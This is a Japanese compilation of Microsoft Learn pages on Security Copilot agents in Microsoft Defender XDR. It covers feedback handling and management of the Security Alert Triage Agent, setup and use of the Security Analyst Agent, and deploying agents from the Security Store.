| [Image: 提供されたフィードバックの中に含まれる無関係な情報に関するエラーメッセージをスクリーンショット]してください提供されたフィードバックの一部は、現在エージェントがこの種の入力をサポートしておらず、そのためレッスンに翻訳できないため対応できません。 | フィードバックを書き直し、ベスト プラクティスに従っていることを確認します。 [ **フィードバックの評価]** を選択して再試行します。 |
| [Image: フィードバックの中のサポートされていない機能に関するエラーメッセージをスクリーンショットしてください] フィードバックにはエージェントがサポートできる意見が含まれていますが、手元のメールには関連性がなく、メモリに保存できる実践的な教訓に変換できません。 | フィードバックを書き直し、サポートできるメールの説明に対応していることを確認します。 次に、[ **フィードバックの評価** ] を選択してやり直します。 |
| [Image: 提供されたフィードバック内のデータが矛盾しているというエラーメッセージをスクリーンショット]してください与えられたフィードバックは、同様のメールに対して以前に送られたフィードバックと競合しています。 | フィードバック管理ページで、フィードバック ID を検索して、競合しているフィードバックを表示します。 レビューに基づいて、次のことができます。- フィードバック管理ページで以前のフィードバックを拒否します。 その後、[ **評価** ] を選択してフィードバックをもう一度挿入します。- 競合しない方法で指定したフィードバックを書き直し、[ **フィードバックの評価** ] を選択してエージェントに新しい入力を再評価します。 |

注:

フィードバックエラーを解決しないことを選択できます。 フィードバックを残し、エージェントを教えるためのボックスをオンにせずに **[保存]** を選択できます。 フィードバックはエージェントのメモリに保存されないため、今後の追跡分類の変更に関するフィードバック管理ページにのみ記載されます。

該当するフィードバックが承認され、保存されると、エージェントは、同じアクセス許可と制御に従って、今後同様のアラートをトリアージするときにそれを適用できます。

### セキュリティ アラート トリアージ エージェントの監視と管理

エージェント メトリックを表示し、エージェントを管理するには、インシデント キューまたは [エージェント] ページの [セキュリティ アラート トリアージ エージェント カード] に移動します。

- **[セキュリティ アラートトリアージ エージェント**] ページを直接開くには、[**Security Copilot &gt;エージェント**] を選択し、[**使用中**のエージェント] で [セキュリティ アラートトリアージ エージェント] を探し、[**エージェントに移動**] を選択します。

    このページは、[ **概要]** と [パフォーマンス] の 2 つのタブ **で**構成されます。

    - [ **概要** ] タブには、エージェントの現在の状態、ID、ロール、および最近のアクティビティの詳細が表示されます。

        [Image: セキュリティアラートトリアージエージェントページの概要タブのスクリーンショット。]

        [ **最近のアクティビティ** ] の一覧からアクティビティを選択して、エージェントの調査とエージェントの完全なワークフローに関する詳細を表示します。

        [Image: セキュリティアラートトリアージエージェントページから開くアクティビティ詳細ペインのスクリーンショット。]

        [ **完全なエージェント ワークフローを表示** する] を選択して、その特定のアクティビティに対するエージェントの意思決定プロセスをグラフィカルに表示します。

        [Image: セキュリティアラートトリアージエージェントページから開く完全なエージェントワークフローページのスクリーンショット。]
    - [ **パフォーマンス** ] タブには、エージェントのアクティビティに関する主要なメトリック (毎日のアクティビティ、平均トリアージ時間 (MTTT)、SCU の消費量など) が表示されます。

        [Image: セキュリティアラートトリアージエージェントページのパフォーマンスタブのスクリーンショット。]

    以下のセクションで説明するように、ページの右上隅にある省略記号 (...) を選択して、エージェントの管理オプションにアクセスします。

    [ **一時停止]** または [ **実行] を** 選択して、エージェントのアクティビティを一時的に停止または再起動します。
- インシデント キューで [セキュリティ アラート トリアージ エージェント] カードを開くには、**[調査] & [応答] &gt; [インシデント] & [アラート] &gt; [インシデント]** を選択します。

    インシデント キューの上にあるセキュリティ アラート トリアージ エージェント カードには、エージェントが真の脅威または誤ったアラームとして分類したアラートを含むインシデントなど、エージェントの主要なメトリックの一部が表示**されます**。

    このデータは、エージェントの影響を示すのに役立ち、より広範な戦略的な会話を通知したり、投資収益率を強調したり、organization全体の自動化のスケーリングに関する意思決定をサポートするために使用できます。

    メトリックは、エージェントのアクティビティに基づいて計算されます。最初に記録されたインシデントから、または過去 30 日間のいずれか新しい方から開始されます。

    [Image: セキュリティアラートトリアージエージェントカードが強調表示されたインシデントキューのスクリーンショット。]

    カードで [**エージェントの管理**] を選択して、[**セキュリティ アラートトリアージ エージェント**] ページを開きます。このページには、パフォーマンス メトリックと管理オプションが追加されています。

#### エージェント設定を編集する

エージェントの設定を編集するには:

1. **Security Copilot &gt; Agents** を選択します。
2. [ **使用中のエージェント] で** [セキュリティ アラート トリアージ エージェント] を探し、[ **エージェントに移動**] を選択します。
3. **省略記号 (...) &gt;を選択します** **[セキュリティ アラートトリアージ エージェント**] ページの右上隅にあるエージェントを編集します。

    [ **エージェントの編集]** ページには、次の 3 つのタブがあります。

    - **アイデンティティと役割** - エージェントのアイデンティティを変更する。 [ **新しい ID の選択] を選択** し、「 エージェントの ID とアクセス許可を割り当てる」で説明されている手順に従います。
    - **フィードバック** - ユーザーから提出されたフィードバックを閲覧・管理します。 詳細については、「 エージェントへのフィードバックの表示と管理」を参照してください。
    - **対応アラート** - エージェントがトリアージできるサポート対象アラートタイプを確認します。 エージェントの特定のアラートの種類をアクティブ化または非アクティブ化するには:

        1. [ **サポートされているアラートの編集] を** 選択して、[ **エージェントでサポートされているアラート** ] ページを開きます。

            [Image: [エージェント編集]ページの[サポートされているアラートを編集]オプションのスクリーンショット。]
        2. 個々のアラートの種類をオンまたはオフに切り替え、[ **更新**] を選択します。

            [Image: 各アラートタイプごとのトグルを含むエージェント対応アラートページのスクリーンショット。]
        3. [ **ロールのアクセス許可の更新]** を選択して更新プログラムを適用します。

            [Image: メール、クラウド、IDアラートのトグル機能があり、更新ボタンが強調表示されたエージェント対応アラートパネルのスクリーンショット。]

#### エージェントへのフィードバックの表示と管理

セキュリティ アラート トリアージ エージェントは、ユーザーが送信したフィードバックから学習し、時間の経過と伴うパフォーマンスを向上させます。 該当するフィードバックをレッスンとしてメモリに格納します。 セキュリティ アラート トリアージ エージェントのフィードバックは、[ **エージェント のフィードバック** ] ページで表示および管理できます。

このページでは、エージェントに送信されたすべてのフィードバックの包括的な一覧を提供します。 フィードバックの各部分について、次のような重要な詳細を確認できます。

- エージェントの元の分類とユーザーが適用した変更
- 分類を変更するときに、ユーザーから提供された元のフィードバック
- エージェントによって生成された翻訳されたレッスン (該当する場合)
- フィードバックの状態: 使用中、使用中ではない、または競合している
- フィードバックを提供したユーザー
- フィードバック送信日、フィードバック ID、アラート ID、インシデント ID

[Image: フィードバック管理ページのスクリーンショット]

次の表では、フィードバックの状態について説明します。

| 状態 | 説明 |
| --- | --- |
| 使用中 | フィードバックはエージェントのメモリ内のレッスンに正常に変換され、同様のインシデントのトリアージと分類に積極的に使用されます。 |
| 競合 | 提供されたフィードバックは、同様のインシデントで以前に提供されたフィードバックと競合しています。 フィードバックエラーを解決する方法について説明します。 |
| 使用されていません | フィードバックは、エージェントのメモリに組み込まれていないか、ユーザーが教えるためのマークを付けなかったかのどちらかです。 却下されたレッスンは「未使用」と表示され、監査のためにのみ保持され、インシデントのトリアージや分類には使用されません。 詳細については、詳細パネルを選択してください。 |

ヒント

フィードバックは個別にのみ管理できます。 現在、複数のフィードバック エントリの一括管理はサポートされていません。

ユーザーが送信したフィードバックを表示および管理するには:

1. **Security Copilot &gt; エージェント**を選択し、**使用中のエージェント**で [セキュリティ アラート トリアージ エージェント] を探して、**エージェントに移動** を選択します。
2. ページの右上の**省略記号 (...) &gt; エージェントの編集**を選択します。 **[エージェントの編集]** ページが開きます。
3. 左側のウィンドウで [ **フィードバック** ] を選択して、[ **エージェント のフィードバック** ] ページを開きます。
4. フィードバックの一覧からエントリを選択して、[ **フィードバックの確認** ] ウィンドウを開きます。
5. 提供されたフィードバックの詳細、エージェントのレッスン、分類の変更、その他の重要な詳細を確認します。

    [Image: フィードバックの確認ペインのスクリーンショット]
6. 特定のフィードバックを拒否するには、[ **フィードバックの拒否**] を選択します。 エージェントは、今後のトリアージの決定でフィードバックの使用を停止します。 監査のため、エントリは **エージェントフィードバック** ページにステータスが**使用されていない**のまま残ります。却下してもエントリは削除されません。

    注:

    提供されたフィードバックを拒否するには、Microsoft Entra IDの**セキュリティ管理者**ロールが必要です。

#### エージェントを削除する

エージェントを削除すると、新しいインシデントのトリアージと分類が停止し、すべてのフィードバックが削除されます。 ただし、以前にトリアージされたインシデントの履歴は、参照のために保持されます。

エージェントを削除するには:

1. **Security Copilot &gt; エージェント**を選択し、**使用中のエージェント**で [セキュリティ アラート トリアージ エージェント] を探して、**エージェントに移動** を選択します。
2. ページの右上隅にある省略記号 (...) を選択し、[削除] を選択 **します**。

### よく寄せられる質問

このセクションでは、セキュリティアラートトリアージエージェントに関するよくある質問に答えます。 エージェントの機能と要件については、「 セキュリティ アラート トリアージ エージェントのしくみ と 前提条件」を参照してください。

#### セキュリティ アラート トリアージ エージェントとは何か、フィッシングトリアージ エージェントとどのように異なるか、また、フィッシング アラートをトリアージするためにエージェントを既に使用している場合は、オンボードする方法を教えてください。

**セキュリティ アラート トリアージ エージェント**は、セキュリティ チームが大規模にアラートをトリアージするのに役立つ、Microsoft Defenderの自律Microsoft Security Copilot エージェントです。 AI 主導の推論を使用してアラートを評価し、評決に到着し、その結論をMicrosoft Defenderインシデントに直接記録して、アナリストが必要なアクションの優先順位を付けるのに役立ちます。

セキュリティアラートトリアージエージェントは [、フィッシングトリアージエージェント](https://learn.microsoft.com/ja-jp/defender-xdr/phishing-triage-agent)と同じエージェントであり、電子メールやコラボレーション以外のアラートの種類をトリアージするように拡張されています。 セキュリティ アラートトリアージ エージェントはモジュール式で、エージェントでトリアージするアラートの種類を選択します。 エージェントは、現在プレビュー段階にあるコンテナーから始まる ID とクラウドのアラートに拡張されるようになりました。 Emailとコラボレーション アラートトリアージ機能は既に一般公開されています (GA)。 サポートされているアラートのセットは、時間の経過と同時に増加することが予想されます。

フィッシング トリアージ エージェントを既に使用している場合は、新しいエージェントをインストールする必要はありません。 既存のエージェントは引き続き動作し、構成を通じて追加のアラートの種類を有効にすることができます。 拡張された機能を利用するには、追加のアラートタイプに関する セキュリティアラートトリアージエージェントの前提条件 を確認し、有効にしたいアラートタイプを選択するためにセキュリティ アラートトリアージエージェントの設定を編集 してください。

既存のフィッシング トリアージの構成とフィードバックは自動的に引き継がれます。 詳細については、「 セキュリティ アラート トリアージ エージェントのしくみ 」および「 セキュリティ アラート トリアージ エージェントの設定」を参照してください。

#### エージェントはいつトリガーされますか?

このエージェントは、新しいアラートが検出されると自動的に実行されます。 サポートされているアラートの種類を解決する組み込みのチューニング 規則は、セットアップ中に無効になります。

#### セキュリティ アラート トリアージ エージェントは信頼できますか?

Microsoft AIエージェントは、厳格な責任ある AI ガイドラインに従い、すべての AI 標準とセーフガードへの準拠を確保するために徹底的なレビューを実施します。 セキュリティ アラート トリアージ エージェントは、これらのコントロールに完全に組み込まれています。 セットアップ中に、エージェントに ID を割り当て、その操作に必要な最小限のアクセス許可で構成し、不要なアクセス許可がないことを確認します。 すべてのエージェント アクティビティが詳細に記録され、アナリストと管理者がいつでも確認できる完全なフローが記録されます。 organizationの環境に適応するためにエージェントに提供されたフィードバックは、ログに記録され、システムに反映され、必要に応じて管理者によるレビューと変更にアクセスできます。

#### エージェントは標準の SOAR ソリューションとどのように異なりますか?

SOAR ソリューションとセキュリティ アラート トリアージ エージェントの両方がセキュリティ操作の側面を自動化する一方で、さまざまなアプローチを使用します。

SOAR ソリューションは、通常、手動構成と継続的なメンテナンスを必要とする定義済みのルールベースのワークフローに依存します。 一方、セキュリティ アラートトリアージ エージェントでは、推論ベースの分析を使用して、Microsoft Defender内のアラートとレコード分類をトリアージし、サポートされている場合は人間の監督とオプションのフィードバックを使用します。

エージェントは、Microsoft Defenderで定義されたアクセス許可とワークフロー内で動作し、既存の調査ツールや応答ツールを置き換えることはありません。

#### エージェントに対する可視性と制御のレベルは何ですか?

Microsoft は、展開から進行中の操作まで、セキュリティ アラート トリアージ エージェントの可視性と制御を維持するためのツールを組織に提供します。 エージェントは、公平性、信頼性、安全性、プライバシー、セキュリティ、包括性、透明性、アカウンタビリティについて、[Microsoftの責任ある AI (RAI) 標準に準拠](https://learn.microsoft.com/ja-jp/copilot/security/rai-faqs-security-copilot-agents)しています。 管理者は、最小特権の原則に従って、インストール中にエージェントの ID とアクセス レベルを構成します。 セキュリティチームと IT チームは、特定のアクションを承認し、パフォーマンスを監視し、Microsoft Defenderで出力を直接確認できます。 容量の消費量とデータ アクセス制限は、管理者によって構成することもできます。

セキュリティ アラート トリアージ エージェントは、ゼロトラスト環境内で動作します。 システムは、各操作の意図とスコープを評価することで、すべてのエージェント アクションに組織ポリシーを適用します。 エージェントによって行われたすべての決定、推論、およびアクションは、Defender 内のデシジョン ツリーとして透過的に文書化され、追跡とコンプライアンスのために Microsoft Purview 監査ログに記録されます。

#### セキュリティ アラートトリアージ エージェントを試す - Microsoft Defenderで設定するにはどうすればよいですか?

エージェントを設定するには、**Microsoft DefenderでSecurity Copilot**にアクセスし、必要な前提条件を満たしている必要があります。 Security Copilotにオンボードしていない場合は、「[Security Copilotの概要](https://learn.microsoft.com/ja-jp/copilot/security/get-started-security-copilot)」を参照するか、Microsoft の担当者にお問い合わせください。 Security Copilotにオンボードした後、エージェントのセットアップ オプションがMicrosoft Defender ポータルで使用できるようになるまで少し時間がかかる場合があります。

#### セキュリティ アラート トリアージ エージェントを試しました。organizationでエージェントに必要な SCU 容量を見積もるにはどうすればよいですか?

エージェントが正常に動作するために、組織に十分な SCU があることを確認することが重要です。 今後 SCU の使用状況を評価し、容量を計画するには、[Security Copilot ポータルの使用状況監視ダッシュボードを](https://securitycopilot.microsoft.com/usage-monitoring)参照し、Microsoft Security Copilot[包含モデル](https://learn.microsoft.com/ja-jp/copilot/security/security-copilot-inclusion)の一部として SKU を受け取る権利があるかどうかをチェックします。 ダッシュボードには、次の情報が表示されます。

- **処理済みメールあたりのコスト**
- **時間経過による容量消費**

ダッシュボード データを Excel にエクスポートして、より詳細な分析を行い、エージェント操作のみをフィルター処理することもできます。

SCU の使用状況のニーズを評価したら、organizationの SCU 容量を更新します。 SKU の管理の詳細については、「[Security Copilotでセキュリティ コンピューティング ユニットの使用状況を管理](https://learn.microsoft.com/ja-jp/copilot/security/manage-usage)する」を参照してください。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/security-analyst-agent"} -->
## Microsoft Security Copilot セキュリティ アナリスト エージェント - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/security-analyst-agent
- Summary: Microsoft Security Copilot の Security Analyst エージェントが、Microsoft Defender ポータルでリスクを特定、評価し、優先順位を付ける方法について学びます。

重要

この記事の一部の情報は、市販される前に大幅に変更される可能性があるプレリリース製品に関するものです。 Microsoft は、ここで提供されるいかなる情報に関して、明示または黙示を問わず、いかなる保証も行いません。

Defender の Security Analyst Agent は、セキュリティ アナリストが次の情報を提供することで、リスクをすばやく特定、評価、優先順位付けするのに役立ちます。

- **柔軟な分析:** セキュリティ データに対してすぐに使用できる分析またはカスタム分析を実行します。 アクション可能で優先順位付けされた分析情報、推奨事項、レポートを取得して、上位の脆弱性とリスクを明らかにします。
- **Data Integration:** 手順に基づいて、Microsoft Defender XDR、Sentinel Log Analytics、Sentinel Data Lake からのデータを分析します。 カスタム データセット分析用に CSV ファイルをアップロードすることもできます (現在はスタンドアロン エクスペリエンスで使用できますが、Defender ではまもなく使用できます)
- **対話型の探索:** データを視覚化して、異常とリスクをより迅速に特定します。
- **会話の支援:** エージェントとチャットし、フォローアップの質問をし、関連する分析を実行して理解を深める

Security Analyst Agent を使用します。パターン分析、傾向分析、時系列と視覚化などの基本的な分析タスクと、異常検出、クラスタリング、ランク付け、リスク スコアリングと優先順位付け、予測と予測モデリングなどのより複雑な分析タスクを実行して、隠れたリスクを明らかにします。 エージェントは、防御性に関する完全な証拠を持つ優先順位付けされた分析情報を生成します。 これは、コードやクエリを記述する必要なく、チャットの最初のエクスペリエンスで Python を使用した高度な分析です。

エージェントは、大量のデータに対して単一または複数ステップの分析を実行でき、反復的な理由と隠れたリスクを明らかにし、詳細な証拠証跡と正当な理由でこれらのリスクを優先します。

### 前提条件とセットアップ要件

エージェントを使用するには、Security CopilotとDefender XDRまたは Sentinel log Analytics または Sentinel Data Lake にアクセスできる必要があります。

#### アクセスとセットアップの要件

エージェントを設定する前に、以下のアクセスおよび設定要件を確認してください。

- **アクセス要件**

選択したデータ ソースに応じて、Microsoft Defender XDR、Microsoft Sentinel Log Analytics ワークスペース、または data Lake Microsoft Sentinelへの読み取りアクセス権が必要です。

- **RBAC とユーザー固有のセットアップ**

エージェントを構成すると、ID に関連付けられ、ユーザー インスタンスにのみ適用されます。

- **マルチ ユーザー サポート**

同じテナント内の他のユーザーは、選択したデータ ソースに必要なアクセス権を持っている場合に、独自の ID を使用してエージェントを構成することもできます。

### Security Analyst エージェントが使用するデータ ソース

エージェントは現在、次の 3 つのデータ ソースをサポートしています。

| データ ソース | 説明 |
| --- | --- |
| **Defender XDR** (既定値) | Microsoft Defender XDR のテレメトリ |
| **Sentinel Log Analytics** | Microsoft Sentinel Log Analytics ワークスペース |
| **Sentinel Data Lake** (Sentinel Data Lake のみの必須ステップ) | Microsoft Sentinel Data Lake |

データ ソースを指定する方法は 2 つあります。

**自然言語プロンプト**: データ ソースを命令に追加します。 以下のサンプルプロンプトを使って、エージェントに権限の昇格や役割昇格イベントの後にSentinel Log Analyticsデータを用いた機密データアクセスが行われるかどうかを調査するよう依頼してください。

```text
Analyze if there are privilege escalation or role elevation activities that are followed by sensitive data access in my enterprise. Please use Sentinel Log Analytics for this.
```

命令でデータ ソースを指定すると、エージェントはそのソースからセキュリティ ログを取得して分析します。 複数のワークスペースがある場合、エージェントは使用するワークスペースを指定するように求めます。

プロンプトで構成すると、変更されるまで、データ ソース設定はセッション全体に対して保持されます。 パフォーマンスを向上させるために、特定のセッションのデータ ソースの変更を 3 に制限することをお勧めします。

**エージェント設定: エージェント設定**を編集して、データ ソースを指定することもできます。

重要

エージェントは常に指示に従います。 エージェント設定とプロンプト命令の間に競合がある場合は、プロンプト命令が優先されます。

いずれかのメソッドを使用してデータ ソースが指定されていない場合、エージェントは最初にDefender XDRからデータを取得しようとします。 もしDefender XDRの取得試みがデータ利用不可や権限の問題で失敗した場合、エージェントはSentinel Log Analyticsから再試行します。

### Security Analyst エージェントを構成する (省略可能)

セットアップを完了せずに、Defender で Security Analyst エージェントを直接実行できます。 エージェントのセットアップは、エージェント ID の定義やデータ ソースの事前構成など、オプションの構成シナリオをサポートするために提供されます。 Defender でエージェントを実行する機能には影響しません。

重要

データ ソースの構成は省略可能です。 プロンプトでデータ ソースを直接指定でき、エージェントは分析の実行時にこれらのプロンプトベースの指示に優先順位を付けます。 プロンプトでデータ ソースが指定されていない場合、エージェントはエージェント設定で構成されたデータ ソースを使用します。

1. Security Copilot (https://securitycopilot.microsoft.com) にサインインします。
2. [ホーム] メニュー アイコンを選択します。
3. **[エージェント]** に移動します。
4. [ **セットアップの準備完了** ] セクションで、[ **Security Analyst Agent**] を選択します。
5. 初回セットアップの場合は、[ **セットアップの準備完了** ] セクションでエージェントを見つけて、[ **セットアップ**] を選択します。 エージェントが少なくとも 1 人のユーザーに対して既に構成されている場合は、[使用しているエージェント] セクションで [Security Analyst Agent] を検索し、[エージェントに移動] をクリックします。

    [Image: セキュリティ アナリスト エージェントの画像 - エージェントに移動]
6. エージェントを構成するために、お好みのデータ ソースの詳細を指定します。

    - **Defender XDR**: すべてのフィールドを空白のままにし、命令の最後に`Use Defender XDR`を指定します。
    - **Sentinel Data Lake** (必須):

        1. `SentinelDataLake` フィールドに  と入力します。
        2. **[Sentinel Data Lake ワークスペース名] フィールドにワークスペース名を**入力します。
        3. 残りのフィールドは空のままにします。
    - **Sentinel Log Analytics ワークスペース**:

        1. `SentinelLogAnalyticsWorkspace` フィールドに  と入力します。
        2. 次のフィールドに **「Log Analytics ワークスペース名」を入力します**。
        3. **[Sentinel Data Lake ワークスペース名**] フィールドは空白のままにし、設定を保存します。

        [Image: セキュリティ アナリスト エージェントの画像 - エージェント チャットの設定]
7. 上部にある [ **エージェントとチャット** ] を選択して、エージェントと対話します。

    [Image: セキュリティ アナリスト エージェントの画像 - エージェントとチャットするボタン]

    新しい分析のために新しいチャットを開始し、履歴チャットを表示およびアクセスし、エージェント セッションからエージェント設定の詳細を表示できます。

    [Image: セキュリティ アナリスト エージェントの画像 - 新しいチャット セッション]

### セキュリティ アナリスト エージェントを使用する

Microsoft Defenderで Security Analyst Agent を使用するには、次の手順を実行します。

1. [Microsoft Defender ポータル](https://defender.microsoft.com)に移動し、[**調査と対応**] で **[高度なハンティング**] を選択します。
2. Copilotを開き、サイドペインの三点メニュー(**「より多くのアクション**」)を選択し、「**セキュリティアナリストエージェントに切り替え**」を選択します。

    [Image: Security Copilotのサイドペインにある「More」アクションメニューのスクリーンショットで、「Security Analyst Agentに切り替え」オプションが表示されています。]
3. 自然言語でセキュリティ分析プロンプトを入力するか、推奨されるプロンプトのいずれかを選択します。
4. タスクが広範な場合は、エージェントの明確な質問に応答して、エージェントが分析の範囲を狭めることができます。
5. 必要に応じて、プロンプトでデータ ソースを指定します。 データ ソースが指定されていない場合、エージェントは分析に必要なデータを特定して取得するために、まず Defender XDR を使用し、次に Sentinel Log Analytics を使用します。
6. 優先順位付けされた結果、支持証拠、推奨事項など、応答を確認します。

    次の例では、エージェントはその結果を証拠と共に要約し、さらに深い調査または封じ込めのいずれかの次の手順に関するコンテキストに基づく推奨事項も提供します。 応答には、ユーザーが操作を続行するように求められる可能性がある、推奨される次のプロンプトの一覧も含まれています。

    [Image: Security Analyst エージェントからのサンプル応答のスクリーンショット。]
7. 同じセッションでフォローアップ プロンプトを続行するか、別の調査のために新しいセッションを開始します。

    注:

    エージェントは複雑な分析を完了するのに数分かかることがあります。
8. KQL クエリを実行し、セキュリティ リスクを理解するために結果を分析する場合は、クエリの [結果] タブの下にある [ **copilot で分析** ] を選択します。 生成された結果に関するエージェントの理由と、緊急の注意が必要な優先順位付けされた分析情報の概要が示されます。

    [Image: 高度なハンティング クエリ結果の [Copilot で分析] アクションを示すスクリーンショット。]
9. 応答のフィードバック ボタンを使用して、出力が役立ったかどうかを共有します。

### スレットハンティングアシスタントに戻す

Threat Hunting Assistantに戻るには、Security Copilotサイドペインの3点メニュー(**More actions**)を選択し、「**Threat Hunting Assistantに切り替え**」を選択してください。

[Image: セキュリティアナリストエージェント側の「More」メニューのスクリーンショットで、「Threat Hunting Assistantに切り替える」オプションが示されています。]

注:

Security Analyst AgentとThreat Hunting Assistantを切り替えると、Security Copilotとの会話がリセットされます。

### セキュリティアナリストエージェント報告書の解釈

このレポートは、分析とサポート証拠の確認に役立つ次のセクションにまとめられます。

#### エグゼクティブサマリーのレビュー

報告書のエグゼクティブサマリーセクションでは、分析がどのように行われたか、取られた手順、考慮されたデータについて明確な説明が提供されています。 フィルター条件、時間範囲、適用されるランク付けをすべて簡単な言語で説明するため、読者はプロセスに簡単に従うことができます。

#### 重要な洞察を振り返る

ここでは、分析から最も重要な結果を見つけ、簡潔で意味のある方法で示します。 各分析情報には、それが重要な理由と、関連する場合は、支持証拠への参照についての簡単な説明が含まれています。

#### レポートの可視化を解釈する

[視覚化] セクションには、レポートに深さと明確さを加えるグラフが含まれており、読者がデータ内のパターンやリレーションシップをすばやく解釈するのに役立ちます。 ビジュアルは、分析に一意の値を提供する場合にのみ含まれます。

#### 報告書の成果物をレビュー

アーティファクトとは、セキュリティアナリストエージェントの報告書に付随する補足ファイルであり、分析されたすべてのエンティティの包括的なCSVや、該当する場合は詳細な証拠ファイルなどです。 これらのリソースを使用すると、読者は結果の背後にある完全なデータセットを探索できます。 成果物には、エージェントがデータを取得するために使用した KQL クエリが含まれます (エージェントはデータ取得にのみ KQL を使用し、Python で分析が行われます)。タスクを実行するために策定された包括的なプランです。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/security-copilot-agents-defender"} -->
## Microsoft Defenderに AI エージェントをデプロイする - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/security-copilot-agents-defender
- Summary: セキュリティ タスクを簡単に実行するのに役立つ、Microsoft Defenderの AI エージェントについて説明します。

Microsoft Defender ポータル内の [Security Store](https://learn.microsoft.com/ja-jp/security/store/what-is-security-store) には、セキュリティタスクを効率的に実行するためのさまざまなエージェントが用意されています。 これらのエージェントには、Microsoft およびパートナーによって発行された[Microsoft Security Copilot エージェント](https://learn.microsoft.com/ja-jp/copilot/security/agents-overview)が含まれます。 これらのエージェントはMicrosoft Defenderと統合され、インシデントトリアージ、調査、脅威ハンティング、脅威インテリジェンスなど、さまざまなセキュリティ操作 (SOC) タスクを実行します。

この記事では、Microsoft Defenderで AI エージェントを検出してデプロイする方法について説明します。

注:

Security Store へのエージェントの発行の詳細については、「エージェントを [Microsoft Security Store に発行する](https://learn.microsoft.com/ja-jp/security/store/publish-a-security-copilot-agent-or-analytics-solution-in-security-store)」を参照してください。

### 前提条件

Security Store からエージェントを購入、デプロイ、使用するには、次のものが必要です。

- [SCU容量でプロビジョニングされたSecurity Copilotワークスペースへのアクセス](https://learn.microsoft.com/ja-jp/copilot/security/get-started-security-copilot)。
- パートナーが公開したエージェントの場合は、[Azure サブスクリプションの共同作成者ロールまたは所有者ロール](https://learn.microsoft.com/ja-jp/marketplace/roles-permissions)が必要です。

### Microsoft Defender ポータルでエージェントを検出してデプロイする

Microsoft Defender ポータルでエージェントを検出してデプロイするには、

1. **[コンテンツ管理] &gt; [セキュリティ ストア]** を選択します。
2. デプロイするエージェントを参照または検索します。
3. エージェントを選択して、その機能、要件、セットアップ手順など、詳細を表示します。
4. エージェントを購入してデプロイするには:

    - 十分なアクセス許可がある場合は、[ **エージェントの取得** ] を選択してデプロイ プロセスを開始します。 詳細については、前提条件をご覧ください。
    - [ **リンクのコピー** ] を選択して、エージェントの詳細ページ URL をコピーし、エージェントを展開するためのアクセス許可がない場合は、セキュリティ管理者と共有します。

        [Image: Microsoft Defender ポータルのセキュリティストアページを示すスクリーンショット。]
    - パートナーが発行したエージェントの場合は、[Microsoft Security Store のドキュメント](https://securitystore.microsoft.com/)で説明されているように、[Security Store Web サイト](https://learn.microsoft.com/ja-jp/security/store/get-agents-in-security-store)で購入と展開を完了します。

        「 [SaaS ソリューションを購入する方法 (プライベート オファー)」](https://learn.microsoft.com/ja-jp/security/store/how-to-purchase-saas-solutions-private-offers)で説明されているように、パブリック オファーまたはプライベート オファーを使用して、パートナーが発行したエージェントの一元的な購入を管理できます。
5. エージェントを購入したら、[**エージェントのSecurity Copilot &gt;**] を選択し、[**セットアップの準備完了**] セクションでエージェントを見つけて、[**セットアップ**] を選択してエージェントのセットアップを開始します。

    パートナーが発行したエージェントの設定、管理、実行の詳細については、「[Security Copilot エージェントの管理](https://learn.microsoft.com/ja-jp/copilot/security/agents-manage#set-up-for-partner-built-agents)」を参照してください。

    Microsoft Security Copilot エージェントの詳細については、Microsoft Defender における Microsoft Security Copilot エージェントを参照してください。

    セットアップ後、エージェントは [使用中の **エージェント] セクションに** 表示されます。

### Microsoft Defender の Microsoft Security Copilot エージェント

このセクションでは、Microsoft Defender ポータルで利用可能な Microsoft Security Copilot エージェントについて説明します。

- セキュリティアラートトリアージエージェント(プレビュー)
- 脅威インテリジェンスブリーフィングエージェント
- 脅威ハンティングアシスタント
- セキュリティアナリストエージェント
- 動的脅威検出エージェント

#### セキュリティ アラート トリアージ エージェント (プレビュー)

注:

セキュリティ アラート トリアージ エージェントは、 [フィッシングトリアージ エージェント](https://learn.microsoft.com/ja-jp/defender-xdr/phishing-triage-agent) と同じエージェントであり、より広範な種類のアラートをトリアージするための拡張機能を備えたエージェントです。 セキュリティ アラート トリアージ エージェントは、プレビューに参加しているお客様のみが使用できます。 プレビューの一部でない場合、フィッシング トリアージ エージェントは引き続き Security Store で使用できます。

[セキュリティ アラートトリアージ エージェント](https://learn.microsoft.com/ja-jp/defender-xdr/security-alert-triage-agent)は、セキュリティ チームが複数のワークロードにわたって大規模にアラートをトリアージするのに役立つ自律エージェントです。 エージェントは、サポートされているセキュリティ ワークロードに対して明確な判定を提供するために、AI 主導の動的推論を適用します。 これはフィッシング [トリアージエージェント](https://learn.microsoft.com/ja-jp/defender-xdr/phishing-triage-agent)と同じエージェントであり、トリアージの精度と効率の測定可能な改善を示しています。 エージェントは、電子メールとコラボレーションのアラート (一般提供)、クラウドと ID のアラート (プレビュー) など、Microsoft Defenderのアラートのより広範なセットをトリアージできるようになりました。 エージェントは自律的に動作し、自然言語での分類判定の透過的な根拠を提供し、アナリストからのフィードバックに基づいて精度を継続的に学習し、向上させます。

| 属性 | 説明 |
| --- | --- |
| ID | 新しいエージェント ID を作成するか、既存のユーザー アカウントに接続する |
| ライセンス | アラートの種類によって異なります。<br>- **メールおよびコラボレーションアラート:**[Microsoft Defender for Office P2](https://learn.microsoft.com/ja-jp/office365/servicedescriptions/office-365-advanced-threat-protection-service-description)<br>- **クラウドアラート:**[Microsoft Defender for Cloud](https://learn.microsoft.com/ja-jp/azure/defender-for-cloud/defender-for-cloud-introduction) および [Microsoft Defender for Containers](https://learn.microsoft.com/ja-jp/azure/defender-for-cloud/defender-for-containers-deployment-overview)<br>- **アイデンティティアラート:**[Entra ID P2ライセンス](https://learn.microsoft.com/ja-jp/entra/fundamentals/licensing)、[Microsoft Defender for Identity](https://learn.microsoft.com/ja-jp/defender-for-identity/what-is)、および[Microsoft Defender for Cloud Apps](https://learn.microsoft.com/ja-jp/defender-cloud-apps/what-is-defender-for-cloud-apps) |
| アクセス許可 | エージェントが動作するには、トリアージしたいアラートの種類に応じて、次の権限が必要です:<br>- **すべてのアラートタイプ:**Security Copilot(読み取り)、セキュリティデータ基本(読み取り)、アラート(管理)<br>- **メールおよびコラボレーションアラート:** メール&コラボレーションメタデータ(読み取り)、メールおよびコラボレーションコンテンツ(読み取り)<br>- **クラウドおよびアイデンティティ アラート:** 基本権限以外に追加の権限は不要 |
